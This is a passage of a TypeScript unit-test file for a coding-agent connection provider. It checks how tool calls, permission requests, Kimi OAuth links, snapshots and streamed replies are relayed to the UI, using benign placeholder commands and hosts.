        seq: 3,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "net-2",
        title: "SandboxNetworkAccess",
        kind: "other",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ host: "example.org" }),
        raw_output: null,
        meta: { claudeCode: { toolName: "SandboxNetworkAccess" } },
      })

      const conn = h.store!.getConnection(TAB)!
      const block = conn.liveMessage?.content.find(
        (b) => b.type === "tool_call" && b.info.tool_call_id === "net-2"
      )
      expect(block?.type === "tool_call" ? block.info.meta : null).toEqual({
        claudeCode: { toolName: "SandboxNetworkAccess" },
      })
      expect(
        parsePermissionToolCall(conn.pendingPermission?.tool_call).networkHost
      ).toBe("example.org")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("exposes Kimi OAuth status before the tool settles and retires its link", async () => {
    const frames: FrameRequestCallback[] = []
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      frames.push(cb)
      return frames.length
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})
    try {
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "kimi_code", "/tmp/x", "sess-1")
      })
      const handlers = latestAttachHandlers()
      let seq = 0
      const emit = (event: Omit<EventEnvelope, "seq" | "connection_id">) => {
        emitAcpEvent(handlers, {
          ...event,
          seq: ++seq,
          connection_id: "spawned-conn",
        } as EventEnvelope)
        act(() => {
          while (frames.length) frames.shift()!(0)
        })
      }
      const call = () => {
        const block = h
          .store!.getConnection(TAB)!
          .liveMessage?.content.find(
            (b) => b.type === "tool_call" && b.info.tool_call_id === "auth-1"
          )
        return block?.type === "tool_call" ? block.info : null
      }
      emit({ type: "status_changed", status: "prompting" } as EventEnvelope)
      emit({
        type: "tool_call",
        tool_call_id: "auth-1",
        title: "mcp__notion__authenticate",
        kind: "other",
        status: "pending",
        content: null,
        raw_input: null,
        raw_output: null,
      } as EventEnvelope)
      emit({
        type: "tool_call_update",
        tool_call_id: "auth-1",
        title: "Authenticating notion",
        status: "inprogress",
        content: null,
        raw_input: "{}",
        raw_output: null,
      } as EventEnvelope)
      const url =
        "https://auth.example.test/authorize?state=a%2Bb&code_challenge=x_y&redirect_uri=http%3A%2F%2F127.0.0.1%3A43127%2Fcallback"
      const progress = `Open this URL in your browser to authorize "notion":\n\n${url}\n\nWaiting for the OAuth callback (timeout 15 min). If you cancel, call this tool again to restart the flow.`
      const update = (title: string | null, status: string | null = null) =>
        emit({
          type: "tool_call_update",
          tool_call_id: "auth-1",
          title,
          status,
          content: null,
          raw_input: null,
          raw_output: null,
        } as EventEnvelope)
      update(progress)
      expect(call()?.status).toBe("inprogress")
      expect(call()?.title).toBe("mcp__notion__authenticate")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
        phase: "waiting",
        url,
      })
      const { buildStreamingTurnsFromLiveMessage } =
        await import("@/stores/conversation-runtime-store")
      const { adaptMessageTurn } =
        await import("@/lib/adapters/ai-elements-adapter")
      const { MOCKUP_ADAPTER_TEXT } =
        await import("@/lib/activity/__fixtures__/mockup-turn")
      const built = buildStreamingTurnsFromLiveMessage(
        42,
        h.store!.getConnection(TAB)!.liveMessage!
      )
      const adapted = adaptMessageTurn(
        built.turns[0]!,
        MOCKUP_ADAPTER_TEXT,
        true,
        new Set(["auth-1"])
      )
      expect(adapted.content.find((p) => p.type === "tool-call")).toMatchObject(
        {
          toolName: "mcp__notion__authenticate",
          meta: { "codeg.kimiMcpOAuth": { phase: "waiting", url } },
        }
      )
      update("Authorized — reconnecting notion…")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
        phase: "reconnecting",
        url: null,
      })
      update(null, "failed")
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
      update(progress)
      expect(call()?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
      emit({
        type: "tool_call_update",
        tool_call_id: "late-auth",
        title: "mcp__notion__authenticate",
        status: "inprogress",
        content: null,
        raw_input: "{}",
        raw_output: null,
        meta: {
          "codeg.kimiMcpOAuth": {
            toolName: "mcp__notion__authenticate",
            server: "notion",
            phase: "waiting",
            url,
          },
        },
      } as EventEnvelope)
      const late = h
        .store!.getConnection(TAB)!
        .liveMessage?.content.find(
          (b) => b.type === "tool_call" && b.info.tool_call_id === "late-auth"
        )
      expect(
        late?.type === "tool_call"
          ? late.info.meta?.["codeg.kimiMcpOAuth"]
          : undefined
      ).toBeNull()
    } finally {
      vi.unstubAllGlobals()
    }
  })

  it("keeps a seen Kimi OAuth binding across a newer snapshot and re-derives its link", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "kimi_code", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    const url =
      "https://auth.example.test/authorize?state=a%2Bb&redirect_uri=http%3A%2F%2F127.0.0.1%3A43127%2Fcallback"
    const progress = `Open this URL in your browser to authorize "notion":\n\n${url}\n\nWaiting for the OAuth callback (timeout 15 min). If you cancel, call this tool again to restart the flow.`
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    } as EventEnvelope)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "auth-1",
      title: "mcp__notion__authenticate",
      kind: "other",
      status: "pending",
      content: null,
      raw_input: null,
      raw_output: null,
    } as EventEnvelope)
    const info = (
      id: string,
      title: string,
      status: string,
      meta: Record<string, unknown> | null = null
    ) => ({
      type: "tool_call" as const,
      info: {
        tool_call_id: id,
        title,
        kind: "other",
        status,
        content: "{}",
        raw_input: "{}",
        raw_output_chunks: [],
        raw_output_total_bytes: 0,
        locations: null,
        meta,
        images: [],
      },
    })
    const hydrate = (eventSeq: number, content: unknown[]) => {
      h.denormalizeSnapshot.mockReturnValue({
        ...snapshotBase(),
        status: "prompting",
        hasPrompted: true,
        eventSeq,
        liveMessage: { id: "lm", role: "assistant", content, startedAt: 1 },
      })
      hydrateSnapshot(handlers, {
        event_seq: eventSeq,
      } as unknown as LiveSessionSnapshot)
    }
    const call = (id: string) => {
      const block = h
        .store!.getConnection(TAB)!
        .liveMessage?.content.find(
          (b) => b.type === "tool_call" && b.info.tool_call_id === id
        )
      return block?.type === "tool_call" ? block.info : null
    }
    // The snapshot keeps Kimi's latest status as the title (the backend's
    // `KimiToolTitles`); the URL comes from it, not from earlier local state.
    hydrate(10, [
      info("auth-1", progress, "in_progress", { keep: 1 }),
      // Never seen opening: fails closed even with the very same status text.
      info("auth-2", progress, "in_progress"),
    ])
    expect(call("auth-1")?.title).toBe("mcp__notion__authenticate")
    expect(call("auth-1")?.meta).toMatchObject({
      keep: 1,
      "codeg.kimiMcpOAuth": { phase: "waiting", url, server: "notion" },
    })
    expect(call("auth-2")?.meta?.["codeg.kimiMcpOAuth"]).toBeUndefined()
    hydrate(20, [
      info("auth-1", "Authorized — reconnecting notion…", "in_progress"),
    ])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toMatchObject({
      phase: "reconnecting",
      url: null,
    })
    hydrate(30, [info("auth-1", "Authenticating notion", "completed")])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toBeNull()
    hydrate(40, [info("auth-1", progress, "in_progress")])
    expect(call("auth-1")?.meta?.["codeg.kimiMcpOAuth"]).toBeUndefined()
  })

  it("keeps a Monitor a monitor through the frames that announce it", async () => {
    // claude-agent-acp 0.98.0, recorded: the call is announced by its tool
    // name with no input, and the input follows in an update that names no
    // tool. That input's `command` alone would read as a shell command.
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    // Tool-call updates flush on the next frame; run frames by hand.
    const frames: FrameRequestCallback[] = []
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      frames.push(cb)
      return frames.length
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})
    const runFrames = () =>
      act(() => {
        while (frames.length > 0) frames.shift()!(0)
      })

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()
      const liveCall = () => {
        const block = h
          .store!.getConnection(TAB)!
          .liveMessage?.content.find(
            (b) => b.type === "tool_call" && b.info.tool_call_id === "toolu_m"
          )
        return block?.type === "tool_call" ? block.info : null
      }
      const liveName = () => {
        const call = liveCall()
        return call
          ? inferLiveToolName({
              title: call.title,
              kind: call.kind,
              rawInput: call.raw_input,
              meta: call.meta,
            })
          : null
      }
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call",
        tool_call_id: "toolu_m",
        title: "Monitor",
        kind: "other",
        status: "pending",
        content: null,
        raw_input: null,
        raw_output: null,
        meta: { claudeCode: { toolName: "Monitor" } },
      })
      runFrames()
      expect(liveName()).toBe("monitor")

      emitAcpEvent(handlers, {
        seq: 3,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_m",
        title: null,
        status: null,
        content: null,
        raw_input: JSON.stringify({
          command: "for i in 1 2 3; do echo event-$i; sleep 2; done",
          description: "probe monitor",
        }),
        raw_output: null,
      })
      runFrames()
      expect(liveCall()?.raw_input).toContain("echo event-$i")
      expect(liveName()).toBe("monitor")

      emitAcpEvent(handlers, {
        seq: 4,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "toolu_m",
        title: null,
        status: "completed",
        content:
          "Monitor started (task bttyx34fg, expires in 5m unless the source ends first; you get one notice at expiry — re-arm if you still need the watch). You will be notified on each event.",
        raw_input: null,
        raw_output: null,
      })
      runFrames()
      expect(liveCall()?.status).toBe("completed")
      expect(liveName()).toBe("monitor")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("never lends a permission request another file's edit text", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "a0",
        new_string: "a1",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit b.ts",
        // camelCase spellings, another file.
        rawInput: { filePath: "/tmp/x/b.ts", oldString: "b0", newString: "b1" },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges).toHaveLength(1)
    expect(parsed.fileChanges[0]).toMatchObject({
      path: "/tmp/x/b.ts",
      oldText: "b0",
      newText: "b1",
    })
  })

  it("does not fill a text-less request from a live input about another file", async () => {
    // The path guard on its own: the request carries no edit text at all, so
    // only the file comparison stands between it and the live input's text.
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "a0",
        new_string: "a1",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit b.ts",
        rawInput: { file_path: "/tmp/x/b.ts" },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges).toHaveLength(1)
    expect(parsed.fileChanges[0]).toMatchObject({
      path: "/tmp/x/b.ts",
      oldText: "",
      newText: "",
    })
  })

  it("leaves a permission request's own edit text alone", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_edit",
      title: "Edit a.ts",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: JSON.stringify({
        file_path: "/tmp/x/a.ts",
        old_string: "stale",
        new_string: "stale",
      }),
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "permission_request",
      request_id: "req-edit",
      tool_call: {
        toolCallId: "toolu_edit",
        title: "Edit a.ts",
        // An older adapter sends the whole input: it is authoritative.
        rawInput: {
          file_path: "/tmp/x/a.ts",
          old_string: "a",
          new_string: "b",
        },
      },
      options: [],
    })

    const parsed = parsePermissionToolCall(
      h.store!.getConnection(TAB)!.pendingPermission?.tool_call
    )
    expect(parsed.fileChanges[0]).toMatchObject({ oldText: "a", newText: "b" })
  })

  it("backfills an already-open permission request when tool input arrives later", async () => {
    const originalRaf = globalThis.requestAnimationFrame
    const originalCancelRaf = globalThis.cancelAnimationFrame
    vi.stubGlobal("requestAnimationFrame", (cb: FrameRequestCallback) => {
      cb(0)
      return 1
    })
    vi.stubGlobal("cancelAnimationFrame", () => {})

    try {
      await mountProvider()

      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
      })

      const handlers = latestAttachHandlers()

      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "permission_request",
        request_id: "req-2",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_2",
        },
        options: [],
      })

      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).command
      ).toBeNull()

      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "tool_call_update",
        tool_call_id: "call_2",
        title: "Bash",
        status: "pending",
        content: null,
        raw_input: JSON.stringify({ command: "pnpm build" }),
        raw_output: null,
      })

      expect(
        parsePermissionToolCall(
          h.store!.getConnection(TAB)!.pendingPermission?.tool_call
        ).command
      ).toBe("pnpm build")
    } finally {
      vi.stubGlobal("requestAnimationFrame", originalRaf)
      vi.stubGlobal("cancelAnimationFrame", originalCancelRaf)
    }
  })

  it("hydrates snapshot permission details from active tool call input", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const handlers = latestAttachHandlers()
    h.denormalizeSnapshot.mockReturnValue({
      connectionId: "spawned-conn",
      status: "connected",
      sessionId: "sess-1",
      modes: null,
      configOptions: null,
      availableCommands: [],
      usage: null,
      liveMessage: {
        id: "live-1",
        role: "assistant",
        startedAt: 0,
        content: [
          {
            type: "tool_call",
            info: {
              tool_call_id: "call_snapshot",
              title: "Bash",
              kind: "execute",
              status: "pending",
              content: null,
              raw_input: JSON.stringify({
                command: "pnpm test -- --runInBand",
                cwd: "/tmp/x",
              }),
              raw_output_chunks: [],
              raw_output_total_bytes: 0,
              locations: null,
              meta: null,
              images: [],
            },
          },
        ],
      },
      pendingPermission: {
        request_id: "req-snapshot",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_snapshot",
        },
        options: [],
      },
      pendingAskQuestion: null,
      pendingUserMessage: null,
      promptCapabilities: null,
      selectorsReady: true,
      supportsFork: false,
      configStale: false,
      configStaleKind: null,
      lastError: null,
      eventSeq: 5,
      activeDelegations: [],
      delegatedChildren: [],
    })
    hydrateSnapshot(handlers, {
      connection_id: "spawned-conn",
      conversation_id: null,
      folder_id: null,
      status: "connected",
      external_id: "sess-1",
      live_message: {
        id: "live-1",
        role: "assistant",
        started_at: new Date(0).toISOString(),
        content: [{ kind: "tool_call_ref", tool_call_id: "call_snapshot" }],
      },
      active_tool_calls: [
        {
          id: "call_snapshot",
          kind: "execute",
          label: "Bash",
          status: "pending",
          input: { command: "pnpm test -- --runInBand", cwd: "/tmp/x" },
          output: null,
          content: null,
          locations: null,
          meta: null,
        },
      ],
      pending_permission: {
        request_id: "req-snapshot",
        tool_call_id: "call_snapshot",
        tool_call: {
          kind: "execute",
          status: "pending",
          toolCallId: "call_snapshot",
        },
        options: [],
        created_at: new Date(0).toISOString(),
      },
      pending_question: null,
      pending_user_message: null,
      active_delegations: [],
      feedback: [],
      feedback_tool_available: false,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [],
      selectors_ready: true,
      config_stale: false,
      config_stale_kind: null,
      event_seq: 5,
    })

    const permission = h.store!.getConnection(TAB)!.pendingPermission
    const parsed = parsePermissionToolCall(permission?.tool_call)
    expect(parsed.title).toBe("Bash")
    expect(parsed.command).toBe("pnpm test -- --runInBand")
    expect(parsed.cwd).toBe("/tmp/x")
  })
})

describe("AcpConnectionsProvider liveMessage sink (mirror out of React)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      // No conversationId → skip discovery → owner spawn (acpConnect).
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("fires with isLive=true and a fresh non-null liveMessage when a turn starts", async () => {
    const handlers = await connectOwner()
    const calls: Array<{ content: unknown; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) =>
      calls.push({ content: lm.content, isLive })
    )

    // status → prompting resets liveMessage to a fresh empty assistant message.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    expect(calls).toHaveLength(1)
    expect(calls[0]!.isLive).toBe(true)
    expect(calls[0]!.content).toEqual([])
  })

  it("relays a subsequent liveMessage change (tool call appended) to the sink", async () => {
    const handlers = await connectOwner()
    const calls: Array<{ len: number; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) =>
      calls.push({ len: lm.content.length, isLive })
    )

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_1",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: "{}",
      raw_output: null,
    })

    expect(calls.length).toBeGreaterThanOrEqual(2)
    const last = calls[calls.length - 1]!
    expect(last.isLive).toBe(true)
    expect(last.len).toBe(1) // the appended tool_call block
  })

  it("stops firing after the returned unregister runs", async () => {
    const handlers = await connectOwner()
    let count = 0
    const unregister = h.actions!.registerLiveMessageSink(TAB, () => {
      count += 1
    })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(count).toBe(1)

    unregister()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(count).toBe(1) // no further fire
  })

  it("does not fire when a transition leaves liveMessage unchanged", async () => {
    const handlers = await connectOwner()
    let count = 0
    h.actions!.registerLiveMessageSink(TAB, () => {
      count += 1
    })

    // connecting → connected never touches liveMessage (stays null).
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(count).toBe(0)
  })

  it("replays the current liveMessage immediately when registering over a live connection", async () => {
    const handlers = await connectOwner()
    // Drive a live message with NO sink registered (e.g. before the panel's
    // registration effect, or a connection reused across a remount).
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_1",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: "{}",
      raw_output: null,
    })

    // Registering now must replay the existing liveMessage once, immediately —
    // otherwise a paused stream (no further delta) would leave the message list
    // blank until the next change.
    const calls: Array<{ len: number; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) =>
      calls.push({ len: lm.content.length, isLive })
    )
    expect(calls).toHaveLength(1)
    expect(calls[0]!.isLive).toBe(true) // still prompting
    expect(calls[0]!.len).toBe(1) // the tool_call block already present
  })

  it("mirrors to the sink BEFORE notifying connection key subscribers", async () => {
    const handlers = await connectOwner()
    const order: string[] = []
    h.actions!.registerLiveMessageSink(TAB, () => order.push("sink"))
    const unsub = h.store!.subscribeKey(TAB, () => order.push("notify"))

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    unsub()

    // The runtime sink runs before the connection's key subscribers are notified
    // for the liveMessage-changing dispatch. (A benign follow-up dispatch that
    // leaves liveMessage unchanged may append another "notify" without re-firing
    // the sink — assert the ordering + single sink, not the total notify count.)
    expect(order[0]).toBe("sink")
    expect(order.filter((x) => x === "sink")).toHaveLength(1)
    expect(order.indexOf("sink")).toBeLessThan(order.indexOf("notify"))
  })

  it("advances lastAppliedSeq on EVENT_APPLIED without waking key subscribers before the stream batch flushes", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    let notifyCount = 0
    const unsub = h.store!.subscribeKey(TAB, () => {
      notifyCount += 1
    })

    // A content_delta queues into the 16ms streaming batch and synchronously
    // dispatches EVENT_APPLIED to advance lastAppliedSeq. Subscribers must not
    // be woken for the internal seq-dedup cursor alone.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "hello",
    })
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(2)
    expect(notifyCount).toBe(0)
    unsub()
  })
})

// #386: a phone backgrounds the page mid-reply and the reply finishes before it
// comes back. Its re-attach is answered with a snapshot (the gap is too long to
// replay) that carries no live message, or finds the connection gone; either way
// the turn's end and the rest of the reply never reach this client. The runtime
// store must hear of it before the panel settles the turn on the head it has.
describe("a turn that ended while this client was not listening", () => {
  const SESSION = "sess-1"
  let markTurnEndUnseen: ReturnType<typeof vi.spyOn>

  beforeEach(async () => {
    const { useConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    markTurnEndUnseen = vi.spyOn(
      useConversationRuntimeStore.getState().actions,
      "markTurnEndUnseen"
    )
  })

  afterEach(() => {
    markTurnEndUnseen.mockRestore()
  })

  /** An owner tab with a turn streaming; returns its attach handlers. */
  async function streamingOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", SESSION)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: SESSION,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "Line 1. ",
    })
    return handlers
  }

  /** The re-attach's answer after the socket came back. */
  function reattachSnapshot(
    handlers: AttachHandlers,
    status: "connected" | "prompting",
    eventSeq: number
  ) {
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      sessionId: SESSION,
      status,
      eventSeq,
    })
    hydrateSnapshot(handlers, {
      event_seq: eventSeq,
    } as unknown as LiveSessionSnapshot)
  }

  it("marks the session when the snapshot finds the turn over, before the panel hears of it", async () => {
    const handlers = await streamingOwner()
    // The panel settles the turn on the re-render that the notification of the
    // status leaving `prompting` triggers; the mark has to be in place by then.
    let markedWhenNotified: boolean | null = null
    const unsubscribe = h.store!.subscribeKey(TAB, () => {
      if (h.store!.getConnection(TAB)?.status === "prompting") return
      markedWhenNotified ??= markTurnEndUnseen.mock.calls.length > 0
    })

    reattachSnapshot(handlers, "connected", 157)
    unsubscribe()

    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(markTurnEndUnseen).toHaveBeenCalledTimes(1)
    expect(markTurnEndUnseen).toHaveBeenCalledWith(SESSION)
    expect(markedWhenNotified).toBe(true)
  })

  it("does not mark when the snapshot finds the turn still running", async () => {
    // Back before the reply finished: the snapshot's live message holds all of
    // it so far, and the turn's end arrives on the stream.
    const handlers = await streamingOwner()

    reattachSnapshot(handlers, "prompting", 84)

    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("does not mark a turn whose end arrived on the stream", async () => {
    const handlers = await streamingOwner()
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: SESSION,
      stop_reason: "end_turn",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // A later re-attach finds nothing new.
    reattachSnapshot(handlers, "connected", 5)

    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("marks the session when the re-attach finds the connection gone mid-turn", async () => {
    // Away long enough for the idle sweep to take the finished connection.
    const handlers = await streamingOwner()

    act(() => {
      handlers.onDetached("connection_gone")
    })

    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(markTurnEndUnseen).toHaveBeenCalledTimes(1)
    expect(markTurnEndUnseen).toHaveBeenCalledWith(SESSION)
  })

  it("does not mark when the connection goes after its turn ended", async () => {
    const handlers = await streamingOwner()
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    act(() => {
      handlers.onDetached("connection_gone")
    })

    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("has the conversation read the reply from the transcript when it settles the turn", async () => {
    // The whole hand-off, through the real runtime store: the tab's session is
    // bound to this agent session and holds the head of the reply.
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { getFolderConversation } = await import("@/lib/api")
    const read = vi.mocked(getFolderConversation)
    read.mockClear()
    resetConversationRuntimeStore()
    const runtime = useConversationRuntimeStore.getState().actions
    const CONVERSATION = -5
    runtime.setExternalId(CONVERSATION, SESSION)
    runtime.setDbConversationId(CONVERSATION, 42)
    try {
      const handlers = await streamingOwner()
      h.actions!.registerLiveMessageSink(TAB, (liveMessage, isLive) =>
        runtime.setLiveMessage(CONVERSATION, liveMessage, isLive)
      )
      // What the panel does on the prompting → idle edge.
      const unsubscribe = h.store!.subscribeKey(TAB, () => {
        if (h.store!.getConnection(TAB)?.status === "connected") {
          runtime.completeTurn(CONVERSATION)
        }
      })

      reattachSnapshot(handlers, "connected", 157)
      unsubscribe()

      expect(read).toHaveBeenCalledWith(42, { tailTurns: 120 })
    } finally {
      // Also stops the read's retry schedule (this suite's read rejects).
      resetConversationRuntimeStore()
    }
  })
})

describe("out-of-turn wire guard + background activity", () => {
  async function mountOwnerConnection() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("drops streaming deltas while the connection is not prompting (Bug-A guard)", async () => {
    const handlers = await mountOwnerConnection()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // Out-of-turn delta (the backend idle loop forwards these between turns):
    // must NOT graft onto a liveMessage. The next status_changed flushes the
    // streaming queue BEFORE the status dispatch, so the drop is exercised
    // deterministically with the pre-flip status still "connected".
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "out-of-turn garbage",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    // Prompting resets liveMessage to an empty shell; the dropped delta must
    // not appear in it.
    const afterPrompting = h.store!.getConnection(TAB)
    expect(afterPrompting?.liveMessage?.content ?? []).toEqual([])

    // In-turn delta flows normally (flushed by the next non-streaming event).
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "real reply",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })
    const conn = h.store!.getConnection(TAB)
    expect(conn?.liveMessage?.content).toEqual([
      { type: "text", text: "real reply" },
    ])
  })

  it("routes parented deltas into separate blocks and drops orphans (claude-agent-acp ≥0.63)", async () => {
    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    // The launching Agent tool call precedes its subagent's chunks on the
    // seq-ordered wire — required by the reducer's parent-presence gate.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_parent",
      title: "Agent",
      kind: "other",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    // main → sub → main within ONE flush window: the queue pre-coalescing
